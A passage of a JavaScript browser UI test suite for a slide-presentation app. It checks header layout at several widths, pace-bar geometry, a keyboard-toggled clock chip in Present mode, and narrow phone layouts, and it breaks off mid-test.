    } finally { await _sesUiLeave(); }
  }},
  { name: "ST4: button at every desktop header width (1024-1440 px); the top bar stays on one line", fn: async () => {
    // Forcing the header width stands in for a window resize (as meridian-CR13).
    await _editorSetup();
    const h = await _waitFor(() => _$("header"), 2000);
    const frames = () => new Promise((r) => requestAnimationFrame(() => requestAnimationFrame(r)));
    const prev = h.style.width;
    const bad = [];
    try {
      for (const w of [1024, 1100, 1280, 1440, 1100, 1024]) {
        h.style.width = `${w}px`;
        for (let f = 0; f < 3; f++) await frames();
        const btns = _$$("button", h).filter((b) => b.offsetParent && !b.closest("[role='group']"));
        const minH = Math.min(...btns.map((b) => b.offsetHeight));
        const wrapped = btns.filter((b) => b.offsetHeight > minH + 8).map((b) => b.title || b.textContent.trim());
        const sb = _sesTbBtn();
        if (!sb || !sb.offsetParent || sb.getBoundingClientRect().width < 1) bad.push(`${w}px: button absent`);
        if (h.scrollWidth > h.clientWidth + 1) bad.push(`${w}px: overflow ${h.scrollWidth}>${h.clientWidth}`);
        if (wrapped.length) bad.push(`${w}px: wrapped ${wrapped.join(", ")}`);
      }
    } finally {
      h.style.width = prev;
      await frames();
    }
    if (bad.length) throw new Error(bad.slice(0, 4).join(" | "));
  }},
]);

uiSuite("session-bar-geometry", [
  { name: "SG1: sessionBarGeom table", fn: async () => {
    const g = (p) => { const r = sessionBarGeom(p); return r && [r.over, r.key, r.lo, r.hi, r.gap, r.you, r.should]; };
    _ssEq(g({ youFrac: 0.6, shouldFrac: 0.25, paceKey: "green" }), [false, "green", 25, 60, 35, 60, 25], "ahead");
    _ssEq(g({ youFrac: 0.2, shouldFrac: 0.5, paceKey: "amber" }), [false, "amber", 20, 50, 30, 20, 50], "behind amber");
    _ssEq(g({ youFrac: 0.1, shouldFrac: 0.7, paceKey: "red" }), [false, "red", 10, 70, 60, 10, 70], "behind red");
    _ssEq(g({ youFrac: 0.4, shouldFrac: 0.4, paceKey: "white" }), [false, "white", 40, 40, 0, 40, 40], "on pace");
    _ssEq(g({ youFrac: 0.3, shouldFrac: 1, paceKey: "red", over: true }), [true, "red", 0, 100, 100, 30, 100], "over");
    _ssEq(g({ youFrac: 0, shouldFrac: 0, paceKey: "green", before: true }), [false, "green", 0, 0, 0, 0, 0], "before start / both 0");
    _ssEq(g({ youFrac: 1, shouldFrac: 1, paceKey: "white" }), [false, "white", 100, 100, 0, 100, 100], "both 1");
    _ssEq(g({ youFrac: 0.123456, shouldFrac: 0.5, paceKey: "amber" }), [false, "amber", 12.35, 50, 37.65, 12.35, 50], "rounding");
    _ssEq(g({ youFrac: NaN, shouldFrac: Infinity, paceKey: "url(x)" }), [false, "white", 0, 0, 0, 0, 0], "non-finite input, unknown key");
    _ssEq(g({ youFrac: -2, shouldFrac: 7, paceKey: "__proto__" }), [false, "white", 0, 100, 100, 0, 100], "clamped, inherited key");
    if (sessionBarGeom(null) !== null || sessionBarGeom("x") !== null) throw new Error("non-object pace must give null");
    const live = computeSessionPace({ est: [60, 60, 60] }, 0, 0, { start: _SS_T0, end: _SS_T0 + 300000 }, _SS_T0 + 1000);
    const lg = sessionBarGeom(live);
    if (lg.key !== live.paceKey || lg.you !== Math.round(live.youFrac * 10000) / 100) throw new Error("geometry does not follow computeSessionPace");
  }},
]);

// ── Present clock chip (v13.80, C key). Each test restores: chip off,
// storage key removed, session null, Present left.
const _clkChip = () => _$("[data-testid='present-clock-chip']");
const _clkBtn = () => _$("[data-testid='present-clock-toggle']");
const _clkKey = async (opts) => { document.activeElement?.blur(); await _wait(50); _key("c", opts); await _wait(150); };
const _clkStored = () => { try { return localStorage.getItem(VELA_PRESENT_CLOCK_KEY); } catch { return "no storage"; } };
const _clkNowOk = (txt) => [Date.now() - 2000, Date.now()].map((t) => fmtClock(t)).includes(txt);
const _clkLeave = async () => {
  if (!_sesUiRoot()) await _sesUiPresent().catch(() => {});
  if (_$("[data-testid='presenter-view']")) { _click("[data-testid='presenter-toggle']"); await _waitFor(() => !_$("[data-testid='presenter-view']"), 1500).catch(() => {}); }
  if (_$text("GALLERY")) { document.activeElement?.blur(); _key("g"); await _waitFor(() => !_$text("GALLERY"), 1500).catch(() => {}); }
  if (_clkBtn()?.getAttribute("aria-pressed") === "true") { _click(_clkBtn()); await _waitFor(() => !_clkChip(), 1000).catch(() => {}); }
  try { localStorage.removeItem(VELA_PRESENT_CLOCK_KEY); } catch {}
  await _sesUiLeave();
};
const _clkOn = async () => { await _clkKey(); return _waitFor(() => _clkChip(), 1500); };

uiSuite("session-clock-chip", [
  { name: "CK1: off by default; C shows and hides it; HH:MM only without a session; 15 px, no clicks, inside Present", fn: async () => {
    const hooks = _sesUiNeedHooks();
    try {
      hooks.setSessionForTest(null);
      try { localStorage.removeItem(VELA_PRESENT_CLOCK_KEY); } catch {}
      await _sesUiPresent();
      await _wait(200);
      if (_clkChip()) throw new Error("chip shown by default");
      const chip = await _clkOn();
      if (!_sesUiRoot().contains(chip)) throw new Error("chip is not inside the Present root");
      if (!/^\d\d:\d\d$/.test(chip.textContent) || !_clkNowOk(chip.textContent)) throw new Error("chip text is not the clock: " + chip.textContent);
      if (_$("[data-testid='present-clock-left']")) throw new Error("time-left part shown without a session");
      const cs = getComputedStyle(chip);
      if (parseFloat(cs.fontSize) < 13) throw new Error("chip font below 13 px");
      if (cs.pointerEvents !== "none") throw new Error("chip takes pointer events");
      if (_clkStored() !== "1") throw new Error("choice not stored: " + _clkStored());
      await _clkKey();
      await _waitFor(() => !_clkChip(), 1500).catch(() => { throw new Error("C did not hide the chip"); });
      if (_clkStored() !== null) throw new Error("storage key not removed: " + _clkStored());
      await _exitFullscreen();
      if (_clkChip()) throw new Error("chip in the editor");
    } finally { await _clkLeave(); }
  }},
  { name: "CK2: Ctrl+C, Cmd+C, Shift+C, Alt+C and C with focus in a text field do not toggle", fn: async () => {
    const hooks = _sesUiNeedHooks();
    let inp = null;
    try {
      hooks.setSessionForTest(null);
      await _sesUiPresent();
      for (const o of [{ ctrlKey: true }, { metaKey: true }, { shiftKey: true }, { altKey: true }]) {
        await _clkKey(o);
        if (_clkChip()) throw new Error("a modified C toggled the chip: " + JSON.stringify(o));
      }
      // The top of the Present key handler already returns for an INPUT /
      // TEXTAREA target. To prove the C guard on document.activeElement, the
      // event goes to window (target is not the field) while the field has focus.
      for (const tag of ["input", "textarea", "select", "contenteditable"]) {
        inp = document.createElement(tag === "contenteditable" ? "div" : tag);
        if (tag === "contenteditable") { inp.contentEditable = "true"; inp.tabIndex = 0; }
        _sesUiRoot().appendChild(inp);
        inp.focus(); await _wait(50);
        if (document.activeElement !== inp) throw new Error(tag + " did not take focus");
        window.dispatchEvent(new KeyboardEvent("keydown", { key: "c", bubbles: true, cancelable: true }));
        await _wait(150);
        if (_clkChip()) throw new Error("C with focus in a " + tag + " toggled the chip");
        inp.remove(); inp = null;
      }
      await _clkOn();
    } finally { if (inp) inp.remove(); await _clkLeave(); }
  }},
  { name: "CK3: live session: running (time left + colour key), before start, over; stale session -> clock only", fn: async () => {
    const hooks = _sesUiNeedHooks();
    try {
      const t = Date.now();
      hooks.setSessionForTest({ start: t - 20 * 60000, end: t + 6 * 60000 });
      await _sesUiPresent();
      await _clkOn();
      let left = await _waitFor(() => _$("[data-testid='present-clock-left']"), 1500);
      if (!/^\d+:\d\d left$/.test(left.textContent)) throw new Error("running text: " + left.textContent);
      if (_clkChip().dataset.timeKey !== "amber" || getComputedStyle(left).color !== _sesRgb(SESSION_PACE_COLORS.amber)) throw new Error("running colour: " + _clkChip().dataset.timeKey);
      if (!_clkNowOk(_$("[data-testid='present-clock-time']").textContent)) throw new Error("clock part: " + _$("[data-testid='present-clock-time']").textContent);
      hooks.setSessionForTest({ start: Date.now() + 5 * 60000, end: Date.now() + 35 * 60000 });
      left = await _waitFor(() => /^starts in \d+:\d\d$/.test(_$("[data-testid='present-clock-left']")?.textContent || "") && _$("[data-testid='present-clock-left']"), 2000).catch(() => { throw new Error("before text: " + _$("[data-testid='present-clock-left']")?.textContent); });
      if (_clkChip().dataset.timeKey !== "white") throw new Error("before colour: " + _clkChip().dataset.timeKey);
      hooks.setSessionForTest({ start: Date.now() - 32 * 60000, end: Date.now() - 2 * 60000 });
      left = await _waitFor(() => /^\+2:\d\d over$/.test(_$("[data-testid='present-clock-left']")?.textContent || "") && _$("[data-testid='present-clock-left']"), 2000).catch(() => { throw new Error("over text: " + _$("[data-testid='present-clock-left']")?.textContent); });
      if (_clkChip().dataset.timeKey !== "red" || getComputedStyle(left).color !== _sesRgb(SESSION_PACE_COLORS.red)) throw new Error("over colour: " + _clkChip().dataset.timeKey);
      hooks.setSessionForTest({ start: Date.now() - 270 * 60000, end: Date.now() - 240 * 60000 });
      await _waitFor(() => !_$("[data-testid='present-clock-left']") && _clkChip(), 2000).catch(() => { throw new Error("stale session still shows the time-left part"); });
      if (!/^\d\d:\d\d$/.test(_clkChip().textContent)) throw new Error("stale text: " + _clkChip().textContent);
    } finally { await _clkLeave(); }
  }},
  { name: "CK4: hidden under the Presenter View and the gallery; back when they close", fn: async () => {
    const hooks = _sesUiNeedHooks();
    try {
      hooks.setSessionForTest({ start: Date.now() - 10 * 60000, end: Date.now() + 20 * 60000 });
      await _sesUiPresent();
      await _clkOn();
      await _sesUiOpenPresenter();
      if (_clkChip()) throw new Error("chip shown with the Presenter View open");
      _key("s");
      await _waitFor(() => !_$("[data-testid='presenter-view']") && _clkChip(), 1500).catch(() => { throw new Error("chip not back after the Presenter View"); });
      document.activeElement?.blur(); await _wait(50);
      _key("g");
      await _waitFor(() => _$text("GALLERY"), 5000);
      if (_clkChip()) throw new Error("chip shown with the gallery open");
      _key("g");
      await _waitFor(() => !_$text("GALLERY") && _clkChip(), 2000).catch(() => { throw new Error("chip not back after the gallery"); });
    } finally { await _clkLeave(); }
  }},
  { name: "CK5: hover button toggles the chip and shows the state in aria-pressed; the choice stays when Present is entered again", fn: async () => {
    const hooks = _sesUiNeedHooks();
    try {
      hooks.setSessionForTest(null);
      await _sesUiPresent();
      const b = await _waitFor(() => _clkBtn(), 1500);
      if (b.tagName !== "BUTTON" || b.title !== "Clock on slide (C)" || b.getAttribute("aria-pressed") !== "false") throw new Error("button: " + b.tagName + " | " + b.title + " | " + b.getAttribute("aria-pressed"));
      _click(b);
      await _waitFor(() => _clkChip() && _clkBtn().getAttribute("aria-pressed") === "true", 1500).catch(() => { throw new Error("button did not show the chip"); });
      await _exitFullscreen();
      await _sesUiPresent();
      await _waitFor(() => _clkChip(), 1500).catch(() => { throw new Error("choice lost after entering Present again"); });
      if (_clkStored() !== "1") throw new Error("stored value: " + _clkStored());
      _click(_clkBtn());
      await _waitFor(() => !_clkChip() && _clkBtn().getAttribute("aria-pressed") === "false", 1500).catch(() => { throw new Error("button did not hide the chip"); });
    } finally { await _clkLeave(); }
  }},
  { name: "CK6: storage that throws: C still toggles the chip and nothing throws", fn: async () => {
    const hooks = _sesUiNeedHooks();
    const P = Storage.prototype, set0 = P.setItem, rm0 = P.removeItem;
    const errs = [];
    const onErr = (e) => errs.push(String(e.message || e));
    window.addEventListener("error", onErr);
    try {
      hooks.setSessionForTest(null);
      await _sesUiPresent();
      P.setItem = function () { throw new Error("blocked"); };
      P.removeItem = function () { throw new Error("blocked"); };
      await _clkOn();
      await _clkKey();
      await _waitFor(() => !_clkChip(), 1500).catch(() => { throw new Error("C did not hide the chip with blocked storage"); });
      if (errs.length) throw new Error("errors: " + errs.join(" | "));
    } finally { P.setItem = set0; P.removeItem = rm0; window.removeEventListener("error", onErr); await _clkLeave(); }
  }},
  { name: "CK7: Space and Enter on the focused clock button toggle the chip and do not change the slide", fn: async () => {
    const hooks = _sesUiNeedHooks();
    try {
      hooks.setSessionForTest(null);
      await _sesUiPresent();
      const b = await _waitFor(() => _clkBtn(), 1500);
      const pos0 = _slidePos();
      if (pos0 == null) throw new Error("no slide position");
      b.focus(); await _wait(50);
      if (document.activeElement !== b) throw new Error("button did not take focus");
      _key(" "); await _wait(200);
      if (_slidePos() !== pos0) throw new Error(`Space changed the slide: ${pos0} -> ${_slidePos()}`);
      if (!_clkChip() || _clkBtn().getAttribute("aria-pressed") !== "true") throw new Error("Space did not show the chip");
      _clkBtn().focus(); await _wait(50);
      _key("Enter"); await _wait(200);
      if (_slidePos() !== pos0) throw new Error(`Enter changed the slide: ${pos0} -> ${_slidePos()}`);
      if (_clkChip() || _clkBtn().getAttribute("aria-pressed") !== "false") throw new Error("Enter did not hide the chip");
    } finally { await _clkLeave(); }
  }},
  { name: "CK8: chip bottom clears the footer, and a bottom-left logo box at every window size; numbers only", fn: async () => {
    if (typeof presentClockBottom !== "function") throw new Error("no chip-bottom helper: the chip does not know the logo");
    const re = /^calc\(max\(([\d.]+)vw, ([\d.]+)vh\) \+ 10px\)$/;
    // K = virtual px the chip clears (0 = the plain 24 px place).
    const parse = (b) => {
      const v = presentClockBottom(b);
      if (v === 24) return null;
      const m = re.exec(v);
      if (!m) throw new Error("bottom is not a numbers-only calc: " + v);
      const kw = +m[1] * VIRTUAL_W / 100, kh = +m[2] * VIRTUAL_H / 100;
      if (Math.abs(kw - kh) > 0.01) throw new Error("vw and vh parts differ: " + v);
      return { k: Math.round(kw), vwP: +m[1], vhP: +m[2] };
    };
    const L = "data:image/png;base64,iVBORw0KGgo=";
    const k = (b) => { const r = parse(b); return r ? r.k : 0; };
    const BL = { enabled: true, logo: L, logoPosition: "bottom-left" };
    _ssEq([null, undefined, { enabled: false, logo: L, logoPosition: "bottom-left", logoSize: 56 }].map(k), [0, 0, 0], "branding off");
    _ssEq([{ enabled: true }, { ...BL, logo: null }, { ...BL, logoPosition: "bottom-right" }, { ...BL, logoPosition: "top-left" }, { ...BL, logoPosition: "top-right" }].map(k), [28, 28, 28, 28, 28], "footer only");
    _ssEq([56, 20, 120, undefined, 0, NaN, -5, 500, Infinity, "80"].map((s) => k({ ...BL, logoSize: s })), [100, 64, 164, 100, 100, 100, 100, 164, 100, 100], "bottom-left logo heights");
    // Screen check: fill-mode scale (computeFillDims) at real window sizes;
    // the chip bottom must be above the logo top (36 + height) and the footer.
    const fillScale = (W, H) => { const rh0 = Math.round(VIRTUAL_W * H / W); const hr = rh0 / VIRTUAL_H; const z = hr <= 1.05 ? 1 : Math.pow(hr, 0.45); return Math.min(W / Math.round(VIRTUAL_W / z), H / Math.round(rh0 / z)); };
    const bad = [];
    for (const [W, H] of [[1920, 1080], [1280, 800], [1024, 768], [1440, 810], [2560, 1080], [1920, 1200], [800, 1000]]) {
      const s = fillScale(W, H);
      for (const h of [20, 56, 120]) {
        const r = parse({ ...BL, logoSize: h });
        const bottom = Math.max(r.vwP * W / 100, r.vhP * H / 100) + 10;
        if (bottom < (36 + h) * s + 4) bad.push(`${W}x${H} h${h}: chip ${bottom.toFixed(1)} logo top ${((36 + h) * s).toFixed(1)}`);
      }
      const f = parse({ enabled: true });
      if (Math.max(f.vwP * W / 100, f.vhP * H / 100) + 10 < 28 * s + 4) bad.push(`${W}x${H}: footer`);
    }
    if (bad.length) throw new Error(bad.slice(0, 4).join(" | "));
  }},
  { name: "CK9: a held C or T key (auto-repeat) toggles once", fn: async () => {
    const hooks = _sesUiNeedHooks();
    try {
      hooks.setSessionForTest(null);
      await _sesUiPresent();
      document.activeElement?.blur(); await _wait(50);
      const h0 = VELA_SESSION_BAR.hidden;
      for (let i = 0; i < 5; i++) {
        _key("c", i ? { repeat: true } : {}); _key("t", i ? { repeat: true } : {});
        await _wait(80);
        if (!_clkChip() || _clkStored() !== "1") throw new Error(`C keydown ${i + 1}: chip ${!!_clkChip()}, stored ${_clkStored()}`);
        if (VELA_SESSION_BAR.hidden !== !h0) throw new Error(`T keydown ${i + 1}: pace bar hidden ${VELA_SESSION_BAR.hidden}`);
      }
    } finally { await _clkLeave(); }
  }},
  { name: "CK10: C and T do nothing in the Presenter View; C does nothing in the gallery", fn: async () => {
    const hooks = _sesUiNeedHooks();
    try {
      hooks.setSessionForTest({ start: Date.now() - 10 * 60000, end: Date.now() + 20 * 60000 });
      await _sesUiPresent();
      await _sesUiOpenPresenter();
      document.activeElement?.blur(); await _wait(50);
      const h0 = VELA_SESSION_BAR.hidden;
      _key("c"); await _wait(150);
      _key("t"); await _wait(150);
      if (_clkStored() !== null) throw new Error("C in the Presenter View wrote storage: " + _clkStored());
      if (VELA_SESSION_BAR.hidden !== h0) throw new Error("T in the Presenter View changed the pace bar");
      _key("s");
      await _waitFor(() => !_$("[data-testid='presenter-view']"), 1500);
      await _wait(150);
      if (_clkChip()) throw new Error("chip on after C in the Presenter View");
      document.activeElement?.blur(); await _wait(50);
      _key("g");
      await _waitFor(() => _$text("GALLERY"), 5000);
      _key("c"); await _wait(150);
      if (_clkStored() !== null) throw new Error("C in the gallery wrote storage: " + _clkStored());
      _key("g");
      await _waitFor(() => !_$text("GALLERY"), 2000);
      await _wait(150);
      if (_clkChip()) throw new Error("chip on after C in the gallery");
    } finally { await _clkLeave(); }
  }},
  { name: "CK11: last 5 min is red; Caps Lock C (no Shift) toggles", fn: async () => {
    const hooks = _sesUiNeedHooks();
    try {
      hooks.setSessionForTest({ start: Date.now() - 26 * 60000, end: Date.now() + 4 * 60000 });
      await _sesUiPresent();
      document.activeElement?.blur(); await _wait(50);
      _key("C"); await _wait(150);
      const left = await _waitFor(() => _$("[data-testid='present-clock-left']"), 1500).catch(() => { throw new Error("Caps Lock C did not show the chip"); });
      if (!/^\d+:\d\d left$/.test(left.textContent)) throw new Error("text: " + left.textContent);
      if (_clkChip().dataset.timeKey !== "red" || getComputedStyle(left).color !== _sesRgb(SESSION_PACE_COLORS.red)) throw new Error("last 5 min colour: " + _clkChip().dataset.timeKey);
      _key("C");
      await _waitFor(() => !_clkChip(), 1500).catch(() => { throw new Error("Caps Lock C did not hide the chip"); });
    } finally { await _clkLeave(); }
  }},
]);

// ━━━ Narrow (portrait) layout ━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━
// A portrait canvas (a phone) lays every slide out as one narrow column
// (SlideContent narrowW, RenderBlock narrowBlockView). These run in the phone
// box of _wp5bPhone and check real geometry: nothing leaves the canvas, the
// layout really changes, and the deck data does not.
const _nrwContent = () => _$$("[data-vela-slide-content]").filter((e) => e.getBoundingClientRect().width > 50).pop() || null;
const _nrwGrid = (c) => _$$("div", c).find((d) => getComputedStyle(d).display === "grid") || null;
const _nrwTracks = (g) => getComputedStyle(g).gridTemplateColumns.trim().split(/\s+/).length;
const _nrwByText = (c, text) => _$$("*", c).filter((e) => e.children.length === 0 && (e.textContent || "").trim() === text).pop() || null;
// Every block root, image and diagram of the slide lies inside the canvas box R.
const _nrwAllInside = (c, R) => {
  for (const e of _$$("[class^='stg-'], img, svg, pre", c)) {
    if (e.closest("[data-no-pdf], [data-zoom-badge]") || e.ownerSVGElement) continue;
    const r = e.getBoundingClientRect();
    if (!(r.width > 0 && r.height > 0)) continue;
    if (!_wp5bInside(r, R, 1.5)) throw new Error(`${e.tagName.toLowerCase()} ${_wp5bBox(r)} is outside the canvas ${_wp5bBox(R)} ("${(e.textContent || "").trim().slice(0, 24)}")`);
  }
};
const _nrwCard = (title, text) => ({ blocks: [{ type: "heading", text: title, size: "lg" }, { type: "text", text, size: "sm" }] });
// Put `blocks` on the second slide, run body(wide viewport), then undo.
const _nrwOnSlide = async (blocks, extra, mark, body) => {
  await _wp5Exit(); await _selectFirstModule();
  const k0 = _wp5Key();
  document.activeElement?.blur?.(); _key("ArrowRight");
  await _waitFor(() => _wp5Key() && _wp5Key() !== k0, 2500).catch(() => { throw new Error("could not move to the second slide"); });
  const past = _hooks().getHistoryCounts().past;
  try {
    await _mrdInject(blocks, { L: undefined, R: undefined, story: undefined, ...(extra || {}) }, (vp) => vp?.textContent.includes(mark) ? vp : null);
    await body();
  } finally {
    await _wp5Exit().catch(() => {});
    await _wp5UndoTo(past);
  }
};
// Enter Present in the phone box; body(content element, canvas box).
// The phone box of _wp5bPhone holds Present only while the browser itself is
// not in fullscreen: a real browser fullscreen fills the screen and ignores
// the box. A headless browser can grant that request to the first test of a
// run. Then leave browser fullscreen (the app leaves Present with it) and
// enter Present again: the second request has no user gesture and is refused.
const _nrwEnter = async () => {
  await _wp5Enter();
  if (!document.fullscreenElement) return;
  await document.exitFullscreen().catch(() => {});
  await _waitFor(() => !document.fullscreenElement && !_wp5Fs(), 2500).catch(() => {});
  await _wp5Exit().catch(() => {});
  await _wp5Enter();
  if (document.fullscreenElement) throw new Error("the browser is in fullscreen, so the phone box cannot hold Present");
};
const _nrwPhonePresent = (body) => _wp5bPhone(async (root) => {
  await _nrwEnter();
  await _wait(700); await _mrdFrame(); // entrance animations end
  const c = _nrwContent();
  if (!c) throw new Error("no slide content in phone Present");
  // The canvas box is the slide itself: the phone box also holds the Present bar.
  await body(c, c.getBoundingClientRect());
  await _wp5Exit();
});
// The phone box of _wp5bPhone narrows Present only (the editor row keeps the
// window width). Give the editor row the phone width, wait for the portrait
// canvas, run body(viewport), then restore.
const _nrwPhoneEditor = (body) => _wp5bPhone(async () => {
  const row = _$("[data-testid='editor-main-row']"); if (!row) throw new Error("no editor row");
  const css = row.getAttribute("style");
  try {
    row.style.width = "390px"; row.style.maxWidth = "390px"; row.style.flex = "1 1 auto";
    const vp = await _waitFor(() => { const v = _mrdViewport(); return v && v.offsetHeight > v.offsetWidth * 1.2 && v.querySelector("[data-vela-narrow]") ? v : null; }, 2500)
      .catch(() => { const v = _mrdViewport(); throw new Error(`phone editor canvas is ${v ? `${v.offsetWidth}x${v.offsetHeight}` : "missing"}, expected a portrait canvas`); });
    await body(vp);
  } finally {
    if (css == null) row.removeAttribute("style"); else row.setAttribute("style", css);
  }
});

uiSuite("narrow-layout", [
  { name: "phone Present: a 4-up card grid becomes 2-up, stays on the canvas, deck data is unchanged", fn: async () => {
    const grid = { type: "grid", cols: 4, gap: 16, items: [_nrwCard("NRW Scope", "only the project"), _nrwCard("Deps", "audit first"), _nrwCard("Secrets", "out of reach"), _nrwCard("Costly", "a human step")] };
    await _nrwOnSlide([{ type: "heading", text: "NRW grid" }, grid], null, "NRW grid", async () => {
      await _nrwPhonePresent(async (c, R) => {
        const g = _nrwGrid(c);
        if (!g) throw new Error("no grid on the slide");
        if (_nrwTracks(g) !== 2) throw new Error(`grid has ${_nrwTracks(g)} column(s) on a phone, expected 2 (canvas ${c.parentElement.offsetWidth}x${c.parentElement.offsetHeight}, narrow ${c.hasAttribute("data-vela-narrow")}, phone box ${Math.round(R.width)}x${Math.round(R.height)}, window ${window.innerWidth}x${window.innerHeight}, contents ${_$$("[data-vela-slide-content]").length})`);
        _nrwAllInside(c, R);
      });
      const b = (_wp5Cur().blocks || []).find((x) => x.type === "grid");
      if (!b || b.cols !== 4 || (b.style && b.style.gridTemplateColumns)) throw new Error(`the narrow render changed the deck grid (cols ${b && b.cols})`);
    });
  }},
  { name: "phone Present: paragraph cards take one column each", fn: async () => {
    const long = "Only happy paths and trusted users were tested, so the signal never reached the cases that fail in production.";
    const grid = { type: "grid", cols: 3, items: [_nrwCard("NRW para", long), _nrwCard("Second", long), _nrwCard("Third", long)] };
    await _nrwOnSlide([grid], null, "NRW para", async () => {
      await _nrwPhonePresent(async (c, R) => {
        const g = _nrwGrid(c);
        if (!g || _nrwTracks(g) !== 1) throw new Error(`grid has ${g ? _nrwTracks(g) : "no"} column(s), expected 1`);
        _nrwAllInside(c, R);
      });
    });
  }},
  { name: "wide Present: the same card grid keeps its 4 columns", fn: async () => {
    const grid = { type: "grid", cols: 4, gap: 16, items: [_nrwCard("NRW wide", "a"), _nrwCard("B", "b"), _nrwCard("C", "c"), _nrwCard("D", "d")] };
    await _nrwOnSlide([grid], null, "NRW wide", async () => {
      await _wp5Enter(); await _wait(300);
      const g = _nrwGrid(_nrwContent());
      if (!g || _nrwTracks(g) !== 4) throw new Error(`grid has ${g ? _nrwTracks(g) : "no"} column(s) on a wide canvas, expected 4`);
    });
  }},
  { name: "phone Present: a two-column slide stacks left above right at full width", fn: async () => {
    await _nrwOnSlide([{ type: "heading", text: "NRW cols" }], { layout: "cols", L: [{ type: "text", text: "NRW-LEFT" }], R: [{ type: "text", text: "NRW-RIGHT" }] }, "NRW-LEFT", async () => {
      await _nrwPhonePresent(async (c, R) => {
        const l = _nrwByText(c, "NRW-LEFT"), r = _nrwByText(c, "NRW-RIGHT");
        if (!l || !r) throw new Error("column text not found");
        const lr = l.getBoundingClientRect(), rr = r.getBoundingClientRect();
        if (rr.top < lr.bottom - 1) throw new Error(`right column ${_wp5bBox(rr)} is not under the left column ${_wp5bBox(lr)}`);
        if (Math.abs(lr.left - rr.left) > 2) throw new Error("the two columns do not share one left edge");
        _nrwAllInside(c, R);
      });
    });
  }},
  { name: "phone Present: a 5-step flow runs top to bottom", fn: async () => {
    const names = ["NRW-A", "NRW-B", "NRW-C", "NRW-D", "NRW-E"];
    await _nrwOnSlide([{ type: "flow", items: names.map((label) => ({ label, icon: "Circle", sublabel: "step" })) }], null, "NRW-A", async () => {
      await _nrwPhonePresent(async (c, R) => {
        const tops = names.map((n) => { const e = _nrwByText(c, n); if (!e) throw new Error(`step ${n} not found`); return e.getBoundingClientRect().top; });
        tops.forEach((t, i) => { if (i > 0 && t <= tops[i - 1] + 4) throw new Error(`step ${names[i]} is not below step ${names[i - 1]}`); });
        _nrwAllInside(c, R);
      });
    });
  }},
  { name: "phone Present: a dense text slide scales down and stays on the canvas", fn: async () => {
    const para = "NRW dense. Feedback lets the loop learn, fix and improve; without a check, every run repeats the same error and nobody sees it.";
    await _nrwOnSlide(Array.from({ length: 14 }, () => ({ type: "text", text: para })), null, "NRW dense", async () => {
      await _nrwPhonePresent(async (c, R) => {
        const inner = c.firstElementChild;
        if (!/scale\(0?\.\d+\)/.test(inner.style.transform)) throw new Error(`dense slide is not scaled (${inner.style.transform || "none"})`);
        _nrwAllInside(c, R);
      });
    });
  }},
  { name: "phone Present: a tall diagram that grows with the width still fits", fn: async () => {
    const svg = { type: "svg", markup: '<svg xmlns="http://www.w3.org/2000/svg" viewBox="0 0 100 400" width="100%"><rect x="2" y="2" width="96" height="396" fill="none" stroke="{{accent}}"/></svg>' };
    await _nrwOnSlide([{ type: "heading", text: "NRW tall" }, svg, { type: "text", text: "A line under the diagram" }], null, "NRW tall", async () => {
      await _nrwPhonePresent(async (c, R) => { _nrwAllInside(c, R); });
    });
  }},
  // The phone box of _wp5bPhone narrows Present only (the editor row keeps the
  // window width), so the test gives the editor row the phone width itself.
  { name: "phone editor: a portrait slide tab shows the portrait canvas; a wide tab and the wide editor keep 960x540", fn: async () => {
    await _nrwOnSlide([{ type: "heading", text: "NRW editor" }], null, "NRW editor", async () => {
      const is169 = () => { const v = _mrdViewport(); return !!v && v.offsetWidth === 960 && v.offsetHeight === 540; };
      if (!is169()) throw new Error(`wide editor canvas is ${_mrdViewport()?.offsetWidth}x${_mrdViewport()?.offsetHeight}, expected 960x540`);
      await _wp5bPhone(async () => {
        const row = _$("[data-testid='editor-main-row']"); if (!row) throw new Error("no editor row");
        const css = row.getAttribute("style");
        try {
          row.style.width = "390px"; row.style.maxWidth = "390px"; row.style.flex = "1 1 auto";
          const vp = await _waitFor(() => { const v = _mrdViewport(); return v && v.offsetHeight > v.offsetWidth * 1.2 ? v : null; }, 2500)
            .catch(() => { const v = _mrdViewport(); throw new Error(`phone editor canvas is ${v ? `${v.offsetWidth}x${v.offsetHeight}` : "missing"}, expected a portrait canvas`); });
          if (vp.offsetWidth > 640) throw new Error(`portrait canvas is ${vp.offsetWidth} virtual px wide`);
          if (!vp.querySelector("[data-vela-narrow]")) throw new Error("the portrait canvas does not use the narrow layout");
          // The AI edits the 16:9 slide: it gets no layout data from this view.
          if (computeSlideLayoutStats(vp) !== null) throw new Error("layout stats were returned for the narrow view");
          // A height change of the tab must not mount the slide again (an open edit would be lost).
          const node = vp.querySelector("[data-vela-slide-content]");
          row.style.height = `${Math.round(row.getBoundingClientRect().height - 60)}px`; row.style.flex = "0 0 auto";
          await _wait(250); await _mrdFrame();
          if (!node.isConnected || _mrdViewport().querySelector("[data-vela-slide-content]") !== node) throw new Error("a height change of the slide tab mounted the slide again");
        } finally {
          if (css == null) row.removeAttribute("style"); else row.setAttribute("style", css);
        }
        // Phone layout with a wide slide tab: the fixed letterbox canvas, not a container-shaped one.
        await _waitFor(is169, 2500).catch(() => { throw new Error(`a wide phone slide tab shows a ${_mrdViewport()?.offsetWidth}x${_mrdViewport()?.offsetHeight} canvas, expected 960x540`); });
      });
      await _waitFor(is169, 2500).catch(() => { throw new Error("the wide editor did not return to the 960x540 canvas"); });
    });
  }},
  { name: "phone Present: the bar under the slide steps the slides and exits; no control floats over the slide", fn: async () => {
    await _nrwOnSlide([{ type: "heading", text: "NRW bar" }], null, "NRW bar", async () => {
      await _wp5bPhone(async (root) => {
        await _nrwEnter(); await _wait(300); await _mrdFrame();
        const R = root.getBoundingClientRect();
        const bar = _$("[data-testid='present-nav-bar']");
        if (!bar) throw new Error("no Present bar in the phone layout");
        const br = bar.getBoundingClientRect(), c = _nrwContent().getBoundingClientRect();
        if (!_wp5bInside(br, R, 1.5)) throw new Error(`bar ${_wp5bBox(br)} is outside the phone box ${_wp5bBox(R)}`);
        if (br.top < c.bottom - 1.5) throw new Error(`bar ${_wp5bBox(br)} covers the slide ${_wp5bBox(c)}`);
        if (_$$(".slide-nav-btn").some((b) => b.getBoundingClientRect().width > 0)) throw new Error("a floating control is over the slide in the phone layout");
        for (const id of ["present-nav-prev", "present-nav-next", "present-nav-exit"]) {
          const b = _$(`[data-testid='${id}']`).getBoundingClientRect();
          if (b.width < 44 || b.height < 44) throw new Error(`${id} is ${Math.round(b.width)}x${Math.round(b.height)} px, under the 44 px touch size`);
